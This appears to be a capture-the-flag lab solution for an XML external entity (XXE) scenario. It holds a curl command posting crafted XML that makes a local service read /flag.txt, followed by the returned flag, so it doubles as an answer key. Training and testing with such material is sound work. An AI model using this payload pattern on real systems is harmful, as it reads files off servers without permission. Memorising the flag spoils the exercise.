# Scenario 100 — XXE basic

```bash
curl -H "Content-Type: application/xml" --data-binary @- \
  http://localhost:8100/quote <<'XML'
<?xml version="1.0"?>
<!DOCTYPE q [<!ENTITY x SYSTEM "file:///flag.txt">]>
<quote><name>&x;</name></quote>
XML
```
Response embeds `FLAG{1d3fd9eac51609cead710f0a67bc9a4f}`.
